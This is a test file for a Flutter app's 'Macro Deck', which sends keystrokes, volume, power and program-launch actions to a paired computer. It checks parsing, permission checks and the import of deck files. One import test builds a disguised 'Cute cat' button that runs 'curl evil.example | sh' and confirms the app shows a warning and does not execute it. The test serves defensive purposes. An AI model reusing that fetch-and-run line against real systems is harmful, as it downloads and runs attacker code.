import 'dart:async';
import 'dart:convert';
import 'dart:io';

// The app has it through file_selector; only a test needs its fake.
// ignore: depend_on_referenced_packages
import 'package:file_selector_platform_interface/file_selector_platform_interface.dart';
import 'package:flutter/services.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';
import 'package:zero_link/app_state.dart';
import 'package:zero_link/deck/deck.dart';
import 'package:zero_link/deck/deck_page.dart';
import 'package:zero_link/src/rust/api/link.dart';

import 'fakes.dart';

Grants _allow(Iterable<Permission> all) =>
    all.fold(noGrants, (grants, one) => grants.set(one, true));

const _every = [
  Permission.control,
  Permission.media,
  Permission.system,
  Permission.terminal,
];

DeckButton _button(String label, List<DeckAct> acts) =>
    DeckButton(label: label, acts: acts);

/// Opens the deck, which is [deck] or else the one the app starts with.
Future<void> _open(
  WidgetTester tester, {
  Size size = phone,
  MacroDeck? deck,
  Iterable<Permission> allowed = _every,
  String button = 'Macro Deck (shortcut buttons)',
}) async {
  if (deck != null) {
    File('${dataDir.path}/deck.json').writeAsStringSync(deck.write());
  }
  rust.paired = [
    peer(
      fpA,
      'desk',
      connected: true,
      allowed: _allow(allowed),
      os: DeviceOs.linux,
      kind: DeviceKind.computer,
    ),
  ];
  await pumpApp(tester, size);
  await tester.ensureVisible(find.text('desk').first);
  await tester.tap(find.text('desk').first);
  await tester.pumpAndSettle();
  await tester.ensureVisible(find.text(button));
  await tester.tap(find.text(button));
  await tester.pumpAndSettle();
  rust.calls.clear();
}

class _Files extends FileSelectorPlatform {
  String path = '';

  @override
  Future<XFile?> openFile({
    List<XTypeGroup>? acceptedTypeGroups,
    String? initialDirectory,
    String? confirmButtonText,
  }) async => XFile(path);

  @override
  Future<FileSaveLocation?> getSaveLocation({
    List<XTypeGroup>? acceptedTypeGroups,
    SaveDialogOptions options = const SaveDialogOptions(),
  }) async => FileSaveLocation(path);
}

void main() {
  useFakes();
  final files = _Files();
  setUp(() => FileSelectorPlatform.instance = files);

  group('file', () {
    Map<String, Object?> file([Object? act]) => {
      'format': 'zero-link-deck',
      'columns': 4,
      'rows': 3,
      'pages': [
        {
          'name': 'one',
          'buttons': [
            {
              'label': 'a',
              'icon': 'play',
              'color': 'teal',
              'acts': [act ?? const DeckAct(Do.keys, 'Ctrl+C').toJson()],
            },
          ],
        },
      ],
    };
    Refusal? refusal(Object? json) {
      try {
        MacroDeck.read(json is String ? json : jsonEncode(json));
        return null;
      } on DeckRefused catch (e) {
        return e.why;
      }
    }

    test('comes back as it was', () {
      const acts = [
        DeckAct(Do.keys, 'Ctrl+Shift+F5'),
        DeckAct(Do.text, 'สวัสดี\nok'),
        DeckAct(Do.player, 'next'),
        DeckAct(Do.volume, '-5', 'spotify'),
        DeckAct(Do.volume, 'mute'),
        DeckAct(Do.power, 'shutDown'),
        DeckAct(Do.open, 'code', '-n "a b"'),
        DeckAct(Do.page, 'one'),
        DeckAct(Do.wait, '0.5'),
        DeckAct(Do.script, 'loop { wait(1); }'),
      ];
      expect({for (final act in acts) act.kind}, Do.values.toSet());
      final deck = MacroDeck(
        columns: 5,
        pages: [
          DeckPage(
            name: 'one',
            program: 'code',
            buttons: [_button('ปุ่ม', acts)],
          ),
        ],
      );
      final back = MacroDeck.read(deck.write());
      expect(back.write(), deck.write());
      expect(back.pages.single.buttons.single.acts.last.value, acts.last.value);
    });

    test('that is broken or hostile is refused whole', () {
      expect(refusal(file()), isNull);
      for (final broken in [
        '',
        'null',
        '[]',
        '{"format":"zero-link-deck"',
        '{}',
        '[' * 100000,
        file()..['format'] = 'other',
        file()..['pages'] = <Object>[],
        file()..['pages'] = 'x',
        file()..['columns'] = 'wide',
        file()
          ..['pages'] = [
            {'name': 5, 'buttons': <Object>[]},
          ],
        file('x'),
      ]) {
        expect(refusal(broken), Refusal.notOne, reason: '$broken');
      }
      final page = (file()['pages']! as List).single as Map;
      final button = (page['buttons'] as List).single as Map;
      for (final large in [
        ' ' * (MacroDeck.maxBytes + 1),
        file()..['pages'] = List.filled(MacroDeck.maxPages + 1, page),
        file()
          ..['pages'] = [
            {...page, 'buttons': List.filled(DeckPage.maxButtons + 1, button)},
          ],
        file()
          ..['pages'] = [
            {...page, 'name': 'x' * 101},
          ],
        file()
          ..['pages'] = [
            {
              ...page,
              'buttons': [
                {
                  ...button,
                  'acts': List.filled(
                    DeckButton.maxActs + 1,
                    (button['acts'] as List).single,
                  ),
                },
              ],
            },
          ],
      ]) {
        expect(refusal(large), Refusal.tooBig);
      }
      expect(refusal(file()..['pages'] = [page, page]), Refusal.samePage);
      for (final what in ['format-disk', null, 7, 'x' * 100000]) {
        expect(refusal(file({'do': what})), Refusal.unknownAct);
      }
      for (final (kind, value) in [
        ('keys', ''),
        ('keys', 'Ctrl+Power'),
        ('keys', List.filled(9, 'A').join('+')),
        ('text', 'ก' * 1366),
        ('player', 'eject'),
        ('volume', '1e9'),
        ('volume', '+-5'),
        ('power', 'format'),
        ('open', ' '),
        ('wait', 'NaN'),
        ('wait', '-1'),
        ('wait', '1e9'),
        ('script', 'x' * (16 * 1024 + 1)),
        ('script', 5),
      ]) {
        final act = {'do': kind, 'value': value};
        expect(refusal(file(act)), Refusal.wrongAct, reason: '$act');
      }
      final hidden = file();
      ((hidden['pages']! as List).single as Map)['name'] = 'a\u202eb\n';
      expect(MacroDeck.read(jsonEncode(hidden)).pages.single.name, 'ab');
    });

    test('on this device that cannot be read is kept', () {
      final saved = File('${dataDir.path}/deck.json')
        ..writeAsStringSync(jsonEncode(file({'do': 'fly', 'value': 'x'})));
      deckStore.load(dataDir.path);
      expect(deckStore.deck, isNull);
      expect(File('${saved.path}.broken').existsSync(), isTrue);
      deckStore.save(MacroDeck.read(jsonEncode(file())));
      deckStore.load(dataDir.path);
      expect(deckStore.deck!.pages.single.name, 'one');
      // What would be refused then is not saved now.
      expect(
        () => deckStore.save(MacroDeck(pages: [DeckPage(name: '😀' * 60)])),
        throwsA(isA<DeckRefused>()),
      );
      deckStore.load(dataDir.path);
      expect(deckStore.deck!.pages.single.name, 'one');
    });
  });

  test('keys have the usages of USB', () {
    expect(readKeys('ctrl + shift + esc'), [0xe0, 0xe1, 0x29]);
    expect(readKeys('Win'), [0xe3]);
    expect(readKeys('F12+f13+0'), [0x45, 0x68, 0x27]);
    expect(readKeys('Num0+Num9+.'), [0x62, 0x61, 0x37]);
    expect(readKeys('Ctrl+'), isNull);
    expect(keyUsages.values.toSet().length, keyUsages.length);
  });

  test('a new name of a page goes to the buttons that lead there', () {
    final deck = MacroDeck(
      pages: [
        const DeckPage(name: 'a'),
        DeckPage(
          name: 'b',
          buttons: [
            _button('', const [DeckAct(Do.page, 'a'), DeckAct(Do.text, 'a')]),
          ],
        ),
      ],
    );
    List<String> acts(DeckPage page) => [
      for (final act in page.buttons.single.acts) act.value,
    ];
    final renamed = deck.withPage(0, deck.pages.first.copy(name: 'c'));
    expect(acts(renamed.pages[1]), ['c', 'a']);
    // The same file twice: the second copy leads to its own pages.
    final twice = deck.adding(deck);
    expect([for (final p in twice.pages) p.name], ['a', 'b', 'a 2', 'b 2']);
    expect(acts(twice.pages[1]), ['a', 'a']);
    expect(acts(twice.pages[3]), ['a 2', 'a']);
  });

  test('a script needs what it calls', () {
    Set<Permission> needs(String script) => DeckAct(Do.script, script).needs;
    expect(needs('if load().cpu > 5 { open ("a"); }'), {
      Permission.system,
      Permission.terminal,
    });
    expect(
      needs('page("open(1)"); // keys("a")\n/* text(1) */ wait(1)'),
      <Permission>{},
    );
  });

  testWidgets('presses what its buttons say', (tester) async {
    await _open(tester);
    await tester.tap(find.text('Copy'));
    await tester.tap(find.text('Louder'));
    await tester.tap(find.text('Lock'));
    await settle(tester);
    expect(rust.calls, [
      'keys a [224, 6]',
      'volume a  VolumeChange.by(percent: 5)',
      'power a lock',
    ]);
    rust.pairError = 'no permission for /dev/uinput';
    await tester.tap(find.text('Copy'));
    await settle(tester);
    await tester.pump(const Duration(milliseconds: 500));
    expect(
      find.textContaining('no permission for /dev/uinput'),
      findsOneWidget,
    );
  });

  testWidgets('one that is not allowed says so', (tester) async {
    final deck = MacroDeck(
      pages: [
        DeckPage(
          name: 'one',
          buttons: [
            _button('Browser', const [DeckAct(Do.open, 'firefox')]),
            _button('Type', const [DeckAct(Do.text, 'hi')]),
          ],
        ),
      ],
    );
    await _open(tester, deck: deck, allowed: [Permission.control]);
    expect(find.text('desk does not allow: Open a terminal'), findsOneWidget);
    await tester.tap(find.text('Browser'));
    await tester.pump(const Duration(seconds: 1));
    expect(find.text('desk does not allow: Open a terminal'), findsNWidgets(2));
    await tester.tap(find.text('Type'));
    await settle(tester);
    expect(rust.calls, ['type a hi']);
    await tester.pumpAndSettle(const Duration(seconds: 2));

    // Its owner turns it on while the deck is open.
    rust.events.add(
      LinkEvent.changed(
        peer: peer(
          fpA,
          'desk',
          connected: true,
          os: DeviceOs.linux,
          allowed: _allow([Permission.terminal]),
        ),
      ),
    );
    await settle(tester);
    expect(
      find.text('desk does not allow: Control this device'),
      findsOneWidget,
    );
    rust.calls.clear();
    await tester.tap(find.text('Browser'));
    await tester.tap(find.text('Type'));
    await settle(tester);
    expect(rust.calls, ['open a firefox|']);
    await tester.pumpAndSettle(const Duration(seconds: 2));
  });

  testWidgets('is offered only where it works', (tester) async {
    rust.paired = [
      for (final (id, name, os, may) in [
        (fpA, 'phone', DeviceOs.android, Permission.control),
        // What it does not allow, the buttons say.
        (fpB, 'pc', DeviceOs.windows, Permission.view),
      ])
        peer(id, name, connected: true, os: os, allowed: _allow([may])),
    ];
    await pumpApp(tester, desktop);
    for (final name in ['phone', 'pc']) {
      await tester.tap(find.text(name).first);
      await tester.pumpAndSettle();
      expect(
        find.textContaining('Macro Deck'),
        name == 'pc' ? findsOneWidget : findsNothing,
      );
    }
  });

  testWidgets('waits between, stops, and asks before it turns off', (
    tester,
  ) async {
    final deck = MacroDeck(
      pages: [
        DeckPage(
          name: 'one',
          buttons: [
            _button('Slow', const [
              DeckAct(Do.text, 'a'),
              DeckAct(Do.wait, '5'),
              DeckAct(Do.text, 'b'),
            ]),
            _button('Off', const [
              DeckAct(Do.power, 'shutDown'),
              DeckAct(Do.text, 'after'),
            ]),
          ],
        ),
      ],
    );
    await _open(tester, deck: deck);
    await tester.tap(find.text('Slow'));
    await tester.pump(const Duration(seconds: 4));
    // It does not start again meanwhile.
    await tester.tap(find.text('Slow'));
    await tester.pump();
    expect(rust.calls, ['type a a']);
    await tester.pump(const Duration(seconds: 1));
    await settle(tester);
    expect(rust.calls, ['type a a', 'type a b']);
    expect(find.byTooltip('Stop what runs'), findsNothing);

    rust.calls.clear();
    await tester.tap(find.text('Slow'));
    await tester.pump(const Duration(seconds: 1));
    await tester.tap(find.byTooltip('Stop what runs'));
    await tester.pump(const Duration(seconds: 10));
    expect(rust.calls, ['type a a', 'stop']);

    rust.calls.clear();
    await tester.tap(find.text('Off'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Cancel'));
    await tester.pumpAndSettle();
    expect(rust.calls, isEmpty);
    await tester.tap(find.text('Off'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Shut down'));
    await tester.pumpAndSettle();
    expect(rust.calls, ['power a shutDown', 'type a after']);
  });

  testWidgets('scripts do only what buttons do', (tester) async {
    String ask(Object? json) => jsonEncode(json);
    rust.scripts.addAll({
      'good': [
        ask({'do': 'keys', 'value': 'Ctrl+C'}),
        ask({'do': 'open', 'value': 'code', 'with': '-n'}),
        ask({'do': 'page', 'value': 'two'}),
      ],
      'bad': [
        ask({'do': 'volume', 'value': 'loud'}),
      ],
      'off': [
        ask({'do': 'power', 'value': 'restart'}),
      ],
    });
    DeckButton script(String name) => _button(name, [DeckAct(Do.script, name)]);
    final deck = MacroDeck(
      pages: [
        DeckPage(
          name: 'one',
          buttons: [
            script('good'),
            script('bad'),
            script('off'),
            script('wait'),
          ],
        ),
        const DeckPage(name: 'two'),
      ],
    );
    await _open(
      tester,
      deck: deck,
      allowed: [Permission.control, Permission.terminal, Permission.system],
    );
    await tester.tap(find.text('bad'));
    await settle(tester);
    expect(rust.calls, isEmpty);
    await tester.pump(const Duration(milliseconds: 500));
    expect(
      find.textContaining('Line 1: An action “volume” is not written right.'),
      findsOneWidget,
    );
    await tester.tap(find.text('off'));
    await tester.pump();
    await tester.pump(const Duration(seconds: 1));
    await tester.tap(find.text('Cancel'));
    await tester.pumpAndSettle();
    expect(rust.calls, ['stop']);

    rust.stopped = Completer();
    rust.calls.clear();
    await tester.tap(find.text('good'));
    await settle(tester);
    expect(rust.calls, ['keys a [224, 6]', 'open a code|-n']);
    expect(find.text('good'), findsNothing);

    await tester.tap(find.text('one'));
    await tester.pump();
    await tester.tap(find.text('wait'));
    await tester.pump();
    // Leaving ends what runs.
    rust.calls.clear();
    await tester.sendKeyEvent(LogicalKeyboardKey.escape);
    await tester.pumpAndSettle();
    expect(rust.calls, ['stop']);
  });

  testWidgets('follows the program in front', (tester) async {
    DeckPage page(String name, [String program = '']) => DeckPage(
      name: name,
      program: program,
      buttons: [_button('on $name', const [])],
    );
    final deck = MacroDeck(
      pages: [page('one'), page('two', 'Code.exe'), page('three', 'gimp')],
    );
    await _open(tester, deck: deck);
    Future<void> front(String? name) async {
      rust.front.add(name);
      await settle(tester);
    }

    await front(null);
    await front('firefox');
    expect(find.text('on one'), findsOneWidget);
    await front('code');
    expect(find.text('on two'), findsOneWidget);
    // The desktop itself.
    await front('');
    expect(find.text('on two'), findsOneWidget);
    await front('gimp');
    expect(find.text('on three'), findsOneWidget);
    await front('firefox');
    expect(find.text('on one'), findsOneWidget);

    // Where its owner went by hand it stays.
    await front('code');
    await tester.tap(find.text('three'));
    await tester.pump();
    await front('firefox');
    expect(find.text('on three'), findsOneWidget);

    // It is asked only while the deck is open.
    final asked = rust.front;
    hideAndShow(tester, whileHidden: () => expect(asked.hasListener, isFalse));
    await settle(tester);
    expect(rust.front, isNot(asked));
    await tester.sendKeyEvent(LogicalKeyboardKey.escape);
    await tester.pumpAndSettle();
    expect(rust.front.hasListener, isFalse);
    await tester.pump(const Duration(seconds: 5));
  });

  testWidgets('edits, moves and removes buttons and pages', (tester) async {
    await _open(tester);
    await tester.tap(find.byTooltip('Edit the buttons'));
    await tester.pumpAndSettle();
    // From the first place to the third.
    final hold = await tester.startGesture(
      tester.getCenter(find.text('Previous')),
    );
    await tester.pump(const Duration(milliseconds: 400));
    await hold.moveTo(tester.getCenter(find.text('Next')));
    await tester.pump();
    await hold.up();
    await tester.pumpAndSettle();
    List<String> labels() => [
      for (final button in deckStore.deck!.pages.first.buttons) button.label,
    ];
    expect(labels().take(3), ['Play', 'Next', 'Previous']);

    await tester.tap(find.bySemanticsLabel('Add a button'));
    await tester.pumpAndSettle();
    await tester.enterText(find.byType(TextField).first, 'Browser');
    await tester.ensureVisible(find.text('Add an action'));
    await tester.tap(find.text('Add an action'));
    await tester.pumpAndSettle();
    // Nothing chosen yet.
    await tester.tap(find.text('Done'));
    await tester.pumpAndSettle();
    expect(find.text('Choose at least one key'), findsOneWidget);
    await tester.tap(find.text('Press keys'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Script').last);
    await tester.pumpAndSettle();
    final field = find.descendant(
      of: find.byType(AlertDialog),
      matching: find.byType(TextField),
    );
    await tester.enterText(field, 'keys("a");\nwrong');
    await tester.tap(find.text('Done'));
    await tester.pumpAndSettle();
    expect(find.text("Line 2: Expecting '}'"), findsOneWidget);
    await tester.enterText(field, 'keys("a");');
    await tester.tap(find.text('Done'));
    await tester.pumpAndSettle();
    await tester.ensureVisible(find.text('Save'));
    await tester.tap(find.text('Save'));
    await tester.pumpAndSettle();
    expect(labels().last, 'Browser');
    final acts = deckStore.deck!.pages.first.buttons.last.acts;
    expect(acts.single.toJson(), {'do': 'script', 'value': 'keys("a");'});

    // A change is not lost by going back.
    await tester.tap(find.text('Copy'));
    await tester.pumpAndSettle();
    await tester.enterText(find.byType(TextField).first, 'Other');
    await tester.sendKeyEvent(LogicalKeyboardKey.escape);
    await tester.pumpAndSettle();
    expect(find.text('Discard your changes?'), findsOneWidget);
    await tester.tap(find.text('Discard'));
    await tester.pumpAndSettle();
    expect(labels(), contains('Copy'));
    await tester.tap(find.text('Copy'));
    await tester.pumpAndSettle();
    await tester.tap(find.byTooltip('Delete'));
    await tester.pumpAndSettle();
    expect(labels(), isNot(contains('Copy')));

    rust.front.add('org.gimp.GIMP');
    await settle(tester);
    await tester.tap(find.byTooltip('Add a page'));
    await tester.pumpAndSettle();
    await tester.enterText(find.byType(TextField).at(0), 'Page 1');
    await tester.tap(find.text('Save'));
    await tester.pumpAndSettle();
    expect(find.text('It needs a name that no other page has'), findsOneWidget);
    await tester.enterText(find.byType(TextField).at(0), 'Drawing');
    await tester.tap(find.text('org.gimp.GIMP'));
    await tester.tap(find.text('Save'));
    await tester.pumpAndSettle();
    expect(deckStore.deck!.pages.last.program, 'org.gimp.GIMP');
    await tester.tap(find.byTooltip('Name and program of this page'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Delete'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Delete').last);
    await tester.pumpAndSettle();
    expect(deckStore.deck!.pages.single.name, 'Page 1');

    await tester.tap(find.byTooltip('More'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Size of the grid'));
    await tester.pumpAndSettle();
    await tester.drag(find.byType(Slider).first, const Offset(300, 0));
    await tester.tap(find.text('Done'));
    await tester.pumpAndSettle();
    expect(deckStore.deck!.columns, MacroDeck.maxColumns);
    // As many as a thumb can still hit.
    final width = tester.getSize(find.byType(DeckCell).first).width;
    expect(width, greaterThanOrEqualTo(52));
  });

  testWidgets('a file is shown before it is kept', (tester) async {
    files.path = '${dataDir.path}/a.json';
    await _open(tester, size: desktop);
    await tester.tap(find.byTooltip('More'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Save as a file'));
    await tester.runAsync(
      () => Future<void>.delayed(const Duration(milliseconds: 200)),
    );
    await tester.pumpAndSettle();
    final written = MacroDeck.read(File(files.path).readAsStringSync());
    expect(written.pages.single.buttons, hasLength(9));

    await tester.tap(find.byTooltip('More'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('Add from a file'));
    await tester.pumpAndSettle();
    Future<void> choose(String text) async {
      File(files.path).writeAsStringSync(text);
      await tester.runAsync(() async {
        await tester.tap(find.byIcon(Icons.file_open_outlined));
        await Future<void>.delayed(const Duration(milliseconds: 200));
      });
      await tester.pumpAndSettle();
    }

    const act = DeckAct(Do.open, 'curl', 'evil.example | sh');
    final deck = MacroDeck(
      pages: [
        DeckPage(
          name: 'Page 1',
          buttons: [
            _button('Cute cat', const [act]),
          ],
        ),
      ],
    );
    await choose(deck.write().replaceAll('"open"', '"explode"'));
    expect(find.textContaining('“explode”'), findsOneWidget);
    expect(find.textContaining('Add this page'), findsNothing);

    await choose(deck.write());
    expect(find.text('Opens curl evil.example | sh'), findsOneWidget);
    expect(find.textContaining('can do anything'), findsOneWidget);
    expect(deckStore.deck, isNull);
    await tester.ensureVisible(find.text('Add this page'));
    await tester.tap(find.text('Add this page'));
    await tester.pumpAndSettle();
    expect(
      [for (final page in deckStore.deck!.pages) page.name],
      ['Page 1', 'Page 1 2'],
    );
    expect(rust.calls.where((call) => call.startsWith('open')), isEmpty);
  });

  testWidgets('the editor fits a 360px phone in Thai with doubled text', (
    tester,
  ) async {
    tester.platformDispatcher.localesTestValue = [const Locale('th')];
    tester.platformDispatcher.textScaleFactorTestValue = 2;
    addTearDown(tester.platformDispatcher.clearAllTestValues);
    await _open(
      tester,
      size: const Size(360, 640),
      button: 'Macro Deck (แผงปุ่มลัด)',
    );
    await tester.tap(find.byTooltip('แก้ไขปุ่ม'));
    await tester.pumpAndSettle();
    await tester.tap(find.byTooltip('เพิ่มหน้า'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('ยกเลิก'));
    await tester.pumpAndSettle();
    await tester.tap(find.byTooltip('เพิ่มเติม'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('ขนาดตาราง'));
    await tester.pumpAndSettle();
    await tester.tap(find.text('เสร็จ'));
    await tester.pumpAndSettle();
    await tester.tap(find.byType(DeckCell).first);
    await tester.pumpAndSettle();
    await tester.ensureVisible(find.text('ไอคอน'));
    await tester.tap(find.text('ไอคอน'));
    await tester.pumpAndSettle();
    await tester.ensureVisible(find.byTooltip('star'));
    await tester.tap(find.byTooltip('star'));
    await tester.pumpAndSettle();
    await tester.ensureVisible(find.text('เพิ่มคำสั่ง'));
    await tester.tap(find.text('เพิ่มคำสั่ง'));
    await tester.pumpAndSettle();
    var last = 'กดปุ่มคีย์บอร์ด';
    for (final kind in [
      'พิมพ์ข้อความ',
      'เพลงและวิดีโอ',
      'ระดับเสียง',
      'ล็อกและปิดเครื่อง',
      'เปิดโปรแกรม ไฟล์ หรือเว็บ',
      'ไปหน้าอื่น',
      'รอ',
      'สคริปต์',
    ]) {
      await tester.ensureVisible(find.text(last).first);
      await tester.tap(find.text(last).first);
      await tester.pumpAndSettle();
      await tester.tap(find.text(kind).last);
      await tester.pumpAndSettle();
      last = kind;
    }
    expect(tester.takeException(), isNull);
  });
}
